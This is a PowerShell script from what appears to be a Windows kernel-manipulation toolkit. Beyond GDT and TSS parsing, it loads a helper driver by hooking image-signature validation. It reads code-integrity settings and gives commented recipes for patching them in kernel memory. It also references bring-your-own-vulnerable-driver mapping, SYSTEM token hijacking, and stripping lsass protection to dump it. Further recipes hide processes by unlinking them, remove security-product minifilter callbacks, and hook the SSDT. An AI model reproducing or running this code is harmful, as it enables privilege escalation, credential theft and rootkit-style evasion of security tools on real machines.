                    $baseHi8    = ($dwordHi -shr 24) -band 0xFF

                    # Access byte breakdown
                    $segType = $accessByte -band 0x0F
                    $sFlag   = ($accessByte -shr 4) -band 1   # 1=code/data, 0=system
                    $dpl     = ($accessByte -shr 5) -band 3
                    $present = ($accessByte -shr 7) -band 1

                    # Flags nibble
                    $longMode    = ($flagsHi -shr 1) -band 1
                    $granularity = ($flagsHi -shr 3) -band 1

                    # 32-bit base from the low descriptor
                    [UInt64]$base32 = ([UInt64]$baseHi8 -shl 24) -bor ([UInt64]$baseMid -shl 16) -bor [UInt64]$baseLow

                    # Full limit
                    [UInt32]$fullLimit = ([UInt32]$limitHi4 -shl 16) -bor [UInt32]$limitLow
                    if ($granularity) { $fullLimit = ($fullLimit -shl 12) -bor 0xFFF }

                    # Detect system descriptor (S=0) - these are 16 bytes in x64
                    $isSystem = ($sFlag -eq 0)
                    [UInt64]$fullBase = $base32

                    if ($isSystem -and ($off + 16 -le $gdtBytes.Length)) {
                        # Upper 8 bytes: Base[63:32] at +8, Reserved at +12
                        $baseUpper32 = [BitConverter]::ToUInt32($gdtBytes, $off + 8)
                        $fullBase = ([UInt64]$baseUpper32 -shl 32) -bor $base32
                    }

                    # Type description
                    $typeName = if ($sFlag) {
                        if ($segType -band 8) { 'Code' } else { 'Data' }
                    } else {
                        switch ($segType) {
                            0x02 { 'LDT' }
                            0x09 { 'TSS64 (Available)' }
                            0x0B { 'TSS64 (Busy)' }
                            0x0C { 'CallGate64' }
                            0x0E { 'IntGate64' }
                            0x0F { 'TrapGate64' }
                            default { "Sys_0x$($segType.ToString('X2'))" }
                        }
                    }

                    # Windows x64 well-known selector names (KGDT64_*)
                    $selectorName = switch ($selector) {
                        0x00 { 'Null' }
                        0x10 { 'R0_CODE' }
                        0x18 { 'R0_DATA' }
                        0x20 { 'R3_CMCODE' }
                        0x28 { 'R3_DATA' }
                        0x30 { 'R3_CODE' }
                        0x40 { 'SYS_TSS' }
                        0x50 { 'R3_CMTEB' }
                        default { '' }
                    }

                    $gdtEntries += [PSCustomObject]@{
                        Selector    = '0x' + $selector.ToString('X4')
                        Name        = $selectorName
                        Base        = '0x' + $fullBase.ToString('X16')
                        Limit       = '0x' + $fullLimit.ToString('X')
                        Type        = $typeName
                        RawType     = '0x' + $segType.ToString('X2')
                        DPL         = $dpl
                        Present     = [bool]$present
                        LongMode    = [bool]$longMode
                        Granularity = [bool]$granularity
                        EntrySize   = $(if ($isSystem) { 16 } else { 8 })
                    }

                    # Advance: 16 bytes for system descriptors, 8 for code/data
                    if ($isSystem) { $off += 16 } else { $off += 8 }
                }
                $info | Add-Member -NotePropertyName 'GDT' -NotePropertyValue $gdtEntries
            } else {
                Write-Warning "Core $core : Failed to read GDT at 0x$($gdtBase.ToString('X16'))"
            }
        }

        # -- Step 6: Parse TSS64 (optional) - fixed IST offset ---------
        if ($IncludeTSS -and $tssBase -ne 0) {
            $tssBytes = Read-KernelSafe -Handle $Handle -VA $tssBase -Size 0x68
            if ($tssBytes -and $tssBytes.Length -eq 0x68) {
                # KTSS64 layout:
                #   +0x00  Reserved    (4 bytes)
                #   +0x04  RSP0        (8 bytes)
                #   +0x0C  RSP1        (8 bytes)
                #   +0x14  RSP2        (8 bytes)
                #   +0x1C  Reserved    (8 bytes)
                #   +0x24  IST1        (8 bytes)   <-- was incorrectly read from 0x1C
                #   +0x2C  IST2        (8 bytes)
                #   +0x34  IST3        (8 bytes)
                #   +0x3C  IST4        (8 bytes)
                #   +0x44  IST5        (8 bytes)
                #   +0x4C  IST6        (8 bytes)
                #   +0x54  IST7        (8 bytes)
                #   +0x5C  Reserved    (8 bytes)
                #   +0x64  Reserved    (2 bytes)
                #   +0x66  IoMapBase   (2 bytes)

                $rsp0 = [BitConverter]::ToUInt64($tssBytes, 0x04)
                $rsp1 = [BitConverter]::ToUInt64($tssBytes, 0x0C)
                $rsp2 = [BitConverter]::ToUInt64($tssBytes, 0x14)

                # IST1-IST7: 7 entries starting at offset 0x24
                $ist = [ordered]@{}
                for ($j = 0; $j -lt 7; $j++) {
                    $istVal = [BitConverter]::ToUInt64($tssBytes, 0x24 + ($j * 8))
                    $ist["IST$($j + 1)"] = '0x' + $istVal.ToString('X16')
                }

                $ioMapBase = [BitConverter]::ToUInt16($tssBytes, 0x66)

                # Flatten IST into individual properties for clean Format-List output
                $tss = [PSCustomObject]@{
                    RSP0      = '0x' + $rsp0.ToString('X16')
                    RSP1      = '0x' + $rsp1.ToString('X16')
                    RSP2      = '0x' + $rsp2.ToString('X16')
                    IST1      = $ist['IST1']
                    IST2      = $ist['IST2']
                    IST3      = $ist['IST3']
                    IST4      = $ist['IST4']
                    IST5      = $ist['IST5']
                    IST6      = $ist['IST6']
                    IST7      = $ist['IST7']
                    IoMapBase = '0x' + $ioMapBase.ToString('X4')
                }
                $info | Add-Member -NotePropertyName 'TSS' -NotePropertyValue $tss
            } else {
                Write-Warning "Core $core : Failed to read TSS at 0x$($tssBase.ToString('X16'))"
            }
        }

        $results += $info
    }

    if ($results.Count -eq 1) { return $results[0] }
    return $results
}
#endregion

Clear-Host
Write-Host

$hFile    = 0L
$IsLoaded = $null -ne (Get-KernelModuleList | ? Name -Match KernelHelper.sys)

if (-not $IsLoaded) {   
    if (-not (Test-Path Function:\Invoke-SeValidateImageHeaderHook)) {
      Write-Error "Load PPLcontrol.ps1 for missing exports"
      return
    }

    # Windows 11 Case, Must Disable HVCI
    # Invoke-Driver, export from PPLcontrol.ps1
    # Invoke-Driver -DriverPath 'D:\Working Project\KernelHelper.sys' -DeviceName KernelHelper
    # $hFile = Session get from printOut

    # Windows 10 Case, HVCI is off by design
    # SeValidateImageHeaderHook, export from PPLcontrol.ps1
    Invoke-SeValidateImageHeaderHook -Install
    $hFile = Get-DriverHandle KernelHelper -LoadService
    Invoke-SeValidateImageHeaderHook -Remove
}

if ($hFile -eq 0L) {
  $hFile = Get-DriverHandle KernelHelper -LoadService
}

Assert-KernelHandle -Handle $hFile
Write-Host

try {
    
    # Job here

    $ntMod  = Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe'
    $ntBase = [Int64]$ntMod.ImageBase

    # CPUID, MSRs & KPCR/IDT/GDT/TSS
    # $cpuid = Invoke-Cpuid -Handle $hFile -FunctionId 0
    # $lstar = (Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000082).Value
    # $gs    = (Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000101).Value

    <#
    # --- KPCR dump with IDT / GDT / TSS ---
    $r = Get-KpcrInfo -Handle $hFile -ProcessorIndex 0 -IncludeIDT -IncludeGDT -IncludeTSS

    # Core info
    Write-Host '=== KPCR / KPRCB ===' -ForegroundColor Cyan
    $r | Format-List -Property Processor, KpcrAddress, SelfPtr, SelfPtrValid,
        GdtBase, IdtBase, TssBase, Irql, MajorVersion, MinorVersion,
        StallScaleFactor, L2CacheSize, KdVersionBlock,
        PrcbAddress, CurrentPrcbPtr, ProcNumber,
        CurrentThread, NextThread, IdleThread,
        NestingLevel, InterruptRequest, RspBase, MxCsr,
        CpuVendor, VendorString, CpuType, CpuID, CpuStep, CpuModel, CpuStepping,
        MHz, TscFrequency, CoresPerPhysical, LogicalPerCore, InitialApicId, FeatureBits,
        Group, GroupSetMember, ParentNode,
        PrcbMajorVersion, PrcbMinorVersion, BuildType,
        KeSystemCalls, KeContextSwitches, InterruptCount, KernelTime, UserTime, DpcTime, InterruptTime

    # GDT table
    if ($r.GDT) {
        Write-Host '=== GDT ===' -ForegroundColor Cyan
        $r.GDT | Format-Table Selector, Name, Type, DPL, Present, LongMode, Base, Limit, EntrySize -AutoSize
    }

    # IDT summary (hooked only, or first 16)
    if ($r.IDT) {
        Write-Host "=== IDT === (HookedCount: $($r.HookedIDTCount))" -ForegroundColor Cyan
        $hooked = @($r.IDT | Where-Object Hooked)
        if ($hooked.Count -gt 0) {
            Write-Host '  Hooked vectors:' -ForegroundColor Yellow
            $hooked | Format-Table VectorHex, ISR, GateType, IST, Module -AutoSize
        } else {
            Write-Host '  No hooked IDT entries detected.' -ForegroundColor Green
            # Show first 32 as sample
            $r.IDT[0..31] | Format-Table VectorHex, ISR, GateType, DPL, IST -AutoSize
        }
    }

    # TSS
    if ($r.TSS) {
        Write-Host '=== TSS64 ===' -ForegroundColor Cyan
        $r.TSS | Format-List
    }
    #>

    # Read TEB->ClientId
    <#
    # mov rax, qword ptr gs:[0x30] & Ret
    $Code = 101,72,139,4,37,48,0,0,0,195
    $TEB  = Invoke-NtCall -Code ($Code) -Return IntPtr
    $RVA  = Resolve-StructInfo -TypeName 'TEB' -NoLog | ? Name -eq ClientId | select -ExpandProperty RVA
    [String]::Format(
        "  - TEB Value : {0}`n  - ProcessID : {1}`n  - ThreadID  : {2}", $TEB, 
        ([Marshal]::ReadInt64($Teb, $RVA)), 
        ([Marshal]::ReadInt64($Teb, ($RVA+8)))
    )
    Write-Host
    #>

    # Invoke, Ring 3 <> Ring 0
    <#
    # Shell Code Test: reads KUSER_SHARED_DATA usermode 0x7FFE0014
    Start-Sleep -Seconds 1
    # mov rax, qword ptr [0x7FFE0014]; ret
    $scUserTime = 0x48, 0x8B, 0x04, 0x25, 0x14, 0x00, 0xFE, 0x7F, 0xC3
    $rawTicks = Invoke-NtCall -Code $scUserTime -Return Int64
    [DateTime]::FromFileTimeUtc($rawTicks)

    Start-Sleep -Seconds 1
    # -- ntdll Test: ntdll!NtQuerySystemTime (JMP trampoline - RtlQuerySystemTime - reads KUSER_SHARED_DATA usermode 0x7FFE0014)
    $fnArgs  = ([Marshal]::AllocHGlobal(8)), 0L
    Invoke-NtCall -Dll ntdll.dll -Function NtQuerySystemTime -Values $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- ntdll Test: ntdll!RtlQuerySystemTime (direct call, skips JMP trampoline - reads KUSER_SHARED_DATA usermode 0x7FFE0014)
    Start-Sleep -Seconds 1
    Invoke-NtCall -Dll ntdll.dll -Function RtlQuerySystemTime -Values $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- ntdll Test: NtQuerySystemInformation class 3 (SystemTimeOfDayInformation - real syscall, returns time in struct at offset 0)
    Start-Sleep -Seconds 1
    $buf = [Marshal]::AllocHGlobal(48)
    Invoke-NtCall -Dll ntdll.dll -Function NtQuerySystemInformation -Values @(3, $buf.ToInt64(), 48, 0) | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($buf))
    [Marshal]::FreeHGlobal($buf)

    # -- syscall Test: Raw syscall instruction (mov r10,rcx / mov eax,0x5A / syscall - traps to kernel NtQuerySystemTime)
    Start-Sleep -Seconds 1
    Invoke-Syscall -Handle $hFile -Name NtQuerySystemTime -Values $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- Ring 0 test: Kernel NtQuerySystemTime via driver IOCTL (ring 0, probes buffer, reads KUSER_SHARED_DATA kernel VA)
    Start-Sleep -Seconds 1
    $RVA = Resolve-SymbolRva -FunctionName NtQuerySystemTime
    Invoke-KernelFunctionAtVa -Handle $hFile ($ntBase + $RVA) -Args $fnArgs | Out-Null
    [DateTime]::FromFileTimeUtc([Marshal]::ReadInt64($fnArgs[0]))

    # -- Ring 0 test: Kernel KeQuerySystemTimeUnsafe via driver IOCTL (ring 0, one instruction: mov rax,[0xFFFFF78000000014])
    Start-Sleep -Seconds 1
    $RVA = Resolve-SymbolRva -FunctionName KeQuerySystemTimeUnsafe
    $RET = Invoke-KernelFunctionAtVa -Handle $hFile ($ntBase + $RVA)
    [DateTime]::FromFileTimeUtc($RET.ReturnValue)

    # -- KUSER_SHARED_DATA Ring-3: Direct usermode read of KUSER_SHARED_DATA.SystemTime (Marshal::ReadInt64 at 0x7FFE0014, no function call)
    Start-Sleep -Seconds 1
    [DateTime]::FromFileTimeUtc(
        ([Marshal]::ReadInt64([IntPtr](0x7FFE0000+0x014))))

    # -- KUSER_SHARED_DATA Ring-3 via Ring-0: Driver Read-ProcessMemory at usermode VA 0x7FFE0014 (ring 0 reads ring 3 mapping of same physical page)
    Start-Sleep -Seconds 1
    $Ret = Read-ProcessMemory -Handle $hFile -ProcessId $PID -TargetAddress (0x7FFE0000+0x014) -Size 8
    [DateTime]::FromFileTimeUtc(
       ([BitConverter]::ToInt64($Ret.Bytes, 0)))

    # -- KUSER_SHARED_DATA Ring-0: Driver Invoke-VARead at kernel VA 0xFFFFF78000000014 (ring 0 reads kernel-side mapping of same physical page)
    Start-Sleep -Seconds 1
    [DateTime]::FromFileTimeUtc(
        (Invoke-VARead -Handle $hFile -VA (0xFFFFF78000000000+0x014) -AsLong))

    # -- KUSER_SHARED_DATA Ring-0: Physical memory read (VA-PA translation then raw DIMM read via MmCopyMemory, deepest possible layer)
    Start-Sleep -Seconds 1
    $PA  = Resolve-VaToPa -Handle $hFile -Va (0xFFFFF78000000000+0x014)
    $Ret = Read-PhysicalMemory  -Handle $hFile -PhysicalAddress $PA -Size 8 -CacheType Cached -UseMmCopyMemory $true
    [DateTime]::FromFileTimeUtc(
       ([BitConverter]::ToInt64($Ret.Bytes, 0)))
    #>

    # Resolve-SymbolRva   -FunctionName MiAllocateVirtualMemory
    # Resolve-SymbolName  -Rva 6781248
    # Resolve-EnumInfo    -TypeName '_PS_PROTECTED_SIGNER' | Format-Table -AutoSize
    # Resolve-StructInfo  -TypeName "KTHREAD" | Format-Table -AutoSize
    # Resolve-StructTree  -TypeName "KTHREAD" -MaxDepth 5
    # Format-StructLayout -TypeName "KTHREAD" -MaxDepth 5

    # g_CiOptions Value
    $CiBase = Get-KernelModuleList | ? Name -EQ 'ci.dll' | select -ExpandProperty ImageBase
    $CiRVA  = Resolve-SymbolRva -BinaryPath "C:\Windows\System32\ci.dll" -FunctionName g_CiOptions
    $CiVal  = Invoke-VARead -Handle $hFile -VA ($CiBase + $CiRVA) -BlockSize 4
    $ciRaw = [System.BitConverter]::ToUInt32($CiVal, 0)
    $matchedFlags = [System.Enum]::GetValues([CodeIntegrityOptions]) | Where-Object {
        $val = [uint32]$_
        $val -ne 0 -and (($ciRaw -band $val) -eq $val)
    }
    "g_CiOptions Flags: {0}" -f ($(if ($matchedFlags) { $matchedFlags -join ', ' } else { 'None' }))

    Get-KernelModuleList | ? Name -Match KernelHelper.sys
    Get-KernelDriverList -Handle $hFile -DriverName KernelHelper.sys

    # Manual driver mapping (AdvCare)
    # Map-Driver -handle $hFile -DriverPath "D:\Software\MS Tools Pack\Post-Exploitation Tools\BYOVD\AdvCare.sys" -DriverName AdvCare -DeviceName AdvCare -DevicePrefix Device

    # Parse object directory
    # Parse-ObjectDirectory -Handle $hFile

    # Resolve-SsdtTable -Handle $hFile -Table SSDT |
    #   Format-Table -Property Index,RVA,PDB,FunctionVA,StackParams,Module,Name,Base,Sub -AutoSize

    # Read Firmware tables
    # Format-FirmwareTables -Handle $hFile
    
    # Enum kernel timers
    # Enum-KernelTimer -Handle $hFile | ? Module -NE 'No DPC' | Sort -Property Module -Descending | Format-Table -AutoSize
    
    # Enum Callbacks
    # Enum-Callback -Handle $hFile -Type Registry | Format-Table -AutoSize
    # $Callbacks = Enum-FltMgrCallbacks -Handle $hFile -IncludeFilterOps #-StepDebug

    # Enum-FltMgrCallbacks -Handle $hFile -IncludeFilterOps #-StepDebug

    <#
    $Callbacks | Group-Object Frame, Filter, Instance, Scope, Slot, Flags, Callback, Module |
        ForEach-Object {
            $g = $_.Group[0]
            [PSCustomObject]@{
                Instances = $_.Count; Frame = $g.Frame; Filter = $g.Filter
                Scope = $g.Scope; Volume = $g.Volume; Slot = $g.Slot
                Flags = $g.Flags; Callback = $g.Callback; Instance = $g.Instance
                Module = $g.Module
            }
        } | Sort-Object Frame, Filter, Scope, Slot |
            Format-Table Instances, Frame, Filter, Scope, Volume, Slot, Flags, Callback, Instance, Module -AutoSize
    #>

    <#
    Remove-FltCallback `
        -Handle $hFile `
        -FilterName 'cmdguard' `
        -Method All
    #>

    # self-mapped PTE walk
    Resolve-VaToPa -Handle $hFile -Va $ntBase #-Log
    # SuperFetch Reverse walk
    Resolve-KernelPhysicalAddress -Handle $hFile -TargetVA $ntBase #-Mode Kernel
    # Cr3 Page Table Walk
    Resolve-PageTableWalk -Handle $hFile -VA64 ([Int64]$ntBase) -ProcessID 4 | select -ExpandProperty PhysicalAddress
    # MmGetPhysicalAddress Api
    Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $ntBase  | select -ExpandProperty PhysicalAddress

    # Write Section, Even for read only section
    # Can cause bsod, use with caution
    # Map-KernelAddress {Bind} / Set-PageBits
    # Write-KernelViaMdl / Write-KernelViaCr0
    # Write-PhysicalMemory // Not bad way at all

    # Bind Kernel Address to user
    #[Int64]$TargetVA = (Get-NtBuildNumber).VA
    #$BindRet = Map-KernelAddress -Handle $hFile -TargetVA $TargetVA #-Kernel -TargetPid ?
    #[Marshal]::ReadInt16($BindRet.Pointer)
    # Now Read/write VA. ! 
    #UnMap-KernelAddress -BindResult $BindRet

    # Page Pte Set / Info
    #$TargetVA = [Int64](Get-gCiOptionsAddress)
    #Test-PageBits -Handle $hFile -Execute
    #Set-PageBits  -Handle $hFile -VA $TargetVA -ProcessId 4 -Access ([PageAccess]::RWX)
    #Get-PageBits  -Handle $hFile -VA64 $TargetVA -ProcessId 4 | Format-List
    # Now Read/write VA. ! 

    # P/A Write 
    # $TargetVA = [Int64]($CiBase + $CiRVA)
    # $Data     = ([Byte[]][System.BitConverter]::GetBytes([Int32]2))
    # $PA       = Resolve-VaToPa -Handle $hFile -Va $TargetVA
    # Write-PhysicalMemory -Handle $hFile -PhysicalAddress $PA -Bytes $Data

    # Write Kernel ViaMdl
    # $TargetVA = [Int64]($CiBase + $CiRVA)
    # Write-KernelViaMdl -Handle $hFile -TargetVA $TargetVA -Data ([Byte[]][System.BitConverter]::GetBytes([Int32]5))
    # Write-KernelViaMdlProtect -Handle $hFile -TargetVA $TargetVA -Data ([Byte[]][System.BitConverter]::GetBytes([Int32]3))
    # Invoke-VARead -Handle $hFile -VA $TargetVA -AsInt

    # Write Kernel Via Cr0 Mode
    # $TargetVA = [Int64]($CiBase + $CiRVA)
    # Write-KernelViaCr0 -Handle $hFile -TargetVA $TargetVA -Bytes ([Byte[]][System.BitConverter]::GetBytes([Int32]2))
    # Invoke-VARead -Handle $hFile -VA $TargetVA -BlockSize 4

    # Invoke-AtomicPatch
    # $cur = Invoke-VARead -Handle $h -Address $addr -Size 8
    # $old = [BitConverter]::ToInt64($cur, 0)
    # $result = Invoke-AtomicPatch -Handle $h -TargetVA $addr -Expected $old -New 0x9090909090909090
    # if ($result.Success) { "Patched!" }

    # Read kernel VA & map PA -> user VA
    # $ntVA = [Int64](Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe').ImageBase
    # $pa   = (Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $ntVA).PhysicalAddress
    # $view = Map-PhysicalMemoryView -Handle $hFile -PhysicalAddress ([Int64]$pa) -Size 4096
    # Unmap-PhysicalMemoryView -Handle $hFile -MappedUserAddress $view.MappedUserAddress

    # Execute arbitrary kernel function via APC injection
    <#
    $ProcID = Start-Process Notepad -PassThru | select -ExpandProperty Id
    $FuncVA = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'PsTerminateProcess')
    $eProc  = Get-ProcessEprocess -Handle $hFile -ProcessId $ProcID | select -ExpandProperty EprocessAddress
    $Params = $([Int64]$eProc, 0L)
    Inject-ThreadApc -Handle $hFile -ProcessId $ProcID -FunctionVA $FuncVA -Args $Params
    #>

    # >>>>>>>>>> 

    # Now you god. System Token, System/TI Token Hijack
    # Set-ProcessToken -Handle $hFile -SourcePid 4 -TargetPid $PID

    # Set SeTcbPrivilege for current Process
    # Set-ProcessPrivileges -Handle $hFile -ProcessId $PID -Action Enable -PrivilegeName "SeTcbPrivilege" | Format-Table -AutoSize

    # Set WinTcb, PP, to open System Process
    # Set-ProcessProtection -Handle $hFile -ProcessId $PID -Signer WinTcb -Type PP

    # <<<<<<<<<<

    # Dump Loaded Process or A Module
    <#
    $ProcID   = (Get-Process -Name lsass).ID
    $ProcSign = Get-ProcessProtection -Handle $hFile -ProcessId $ProcID
    Set-ProcessProtection -Handle $hFile -ProcessId $ProcID -Signer None -Type None -NoLog | Out-Null
    #Resolve-ProcessDump-ProcessId $ProcID -OutPath "C:\Users\Administrator\Desktop\lsass_modules" -DumpAll
    #Resolve-ProcessDump -ProcessId $ProcID -OutPath "C:\Users\Administrator\Desktop\lsasrv_unpacked.dll" -ModuleName lsasrv.dll
    Set-ProcessProtection -Handle $hFile -ProcessId $ProcID -Signer $ProcSign.Signer -Type $ProcSign.Type -NoLog | Out-Null
    #>

    # Unhook Process Ntdll calls
    # Invoke-UnhookProcess -Handle $hFile -ProcessId $PID

    # Read process / VA / PA / page-table walk
    # $pt = Resolve-PageTableWalk -Handle $hFile -VA64 ([Int64]$TargetVA) -ProcessID $PID
    # (Read-PhysicalMemory -Handle $hFile -PhysicalAddress ([Int64]$pt.PhysicalAddress) -Size 8 -CacheType Cached).Bytes

    # Unhook Notepad process from ActiveList
    <#
    $ProcObj = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru
    $ProcID  = $ProcObj.ID
    $hProc   = $ProcObj.Handle
    Start-Sleep -Milliseconds 500

    Unhook-ProcessTarget -Handle $hFile -TargetPid $ProcID -ActiveProcessLinksOffset $linksOff | Out-Null
    $ProcList = @((Get-ProcessList -Handle $hFile -Source ActiveLinks).Processes | Where-Object PID -eq $ProcID)
    "Is Process Exist  Status : {0}" -f ($ProcList.Count -gt 0)

    # Nt call vs User call, 0 True vs 0 False
    $ProcGone = (Invoke-NtCall `
        -Dll ntdll.dll `
        -Function ZwTerminateProcess `
        -Values @($hProc, 0L) `
        -Return Int32) -ge 0
    "Process Terminate Status : {0}" -f $ProcGone
    #>

    # Terminate test Notepad process via PsTerminateProcess
    <#
    $psRva  = Resolve-SymbolRva -FunctionName PsTerminateProcess
    $ntBase = (Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe').ImageBase
    $proc   = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru
    $eProc  = (Get-ProcessEprocess -Handle $hFile -ProcessId $proc.Id).EprocessAddress
    if ($ntBase -ne 0 -and $eProc -ne 0) {
      $funcVA  = [Int64]$ntBase + [Int64]$psRva
      $callRes = Invoke-KernelFunctionAtVa -Handle $hFile -FunctionVA $funcVA -Args @([Int64]$eProc, 0L)
      Write-Host ("  [+] Call VA        : Ret 0x{0:X} | {1}" -f $callRes.ReturnValue, $callRes.Status.NTSTATUS)
    }
    #>

    # Terminate test Notepad process via SsdtHook
    <#
    $ProcID = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru |
        Select-Object -ExpandProperty Id
    $eProc = Get-ProcessEprocess -Handle $hFile -ProcessId $ProcID |
        Select-Object -ExpandProperty EprocessAddress
    $ctx = Set-SsdtHook -Handle $hFile `
        -Hook "NtCreateProfile" `
        -FuncName PsTerminateProcess `
        -Resolve Symbol `
        -Index 2
    Invoke-NtCall `
        -Dll ntdll.dll `
        -Function NtCreateProfile `
        -Values @($eProc, 0L) `
        -Return Int64
    Set-SsdtHook -Remove -Context $ctx
    #>

    # Get-ProcessList  -Handle $hFile -Source CsrList | select -ExpandProperty Processes
    # Get-EprocessInfo -Handle $hFile -ProcessId $PID

    # Get Thread Info For Specific Process
    # Get-ThreadInfo -Handle $hFile -ProcessID $PID -Format

    # Enum-ProcessHandles -Handle $hFile -ProcessId $Pid `
    #    -IncludeObjectInfo -IncludeBodyFields |
    #    Format-Table Handle, Type, Refs, Status, Detail -AutoSize
}
finally {
  Release-IntPtr $hFile -Method NtHandle
}